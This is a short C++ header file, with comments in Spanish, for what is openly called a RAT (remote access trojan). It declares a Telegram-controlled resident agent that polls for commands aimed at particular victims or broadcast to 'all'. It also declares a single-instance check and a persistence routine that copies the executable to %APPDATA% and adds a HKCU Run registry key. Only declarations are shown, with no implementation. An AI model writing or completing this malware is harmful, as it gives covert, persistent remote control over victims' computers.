#pragma once
#include <string>

// Agente residente Telegram: loop getUpdates con comandos por objetivo.
// IDs: user, host o user@host (case-insensitive), mas "all" para broadcast.

// Si ya hay una instancia residente, devuelve false (el llamador debe salir).
bool ClaimRatInstance();
// Copia el exe a %APPDATA% + Run key HKCU (best effort, sin crash).
void InstallRatPersistence();
// Bucle infinito de comandos. No retorna.
void RunRat(const std::string& user, const std::string& host);
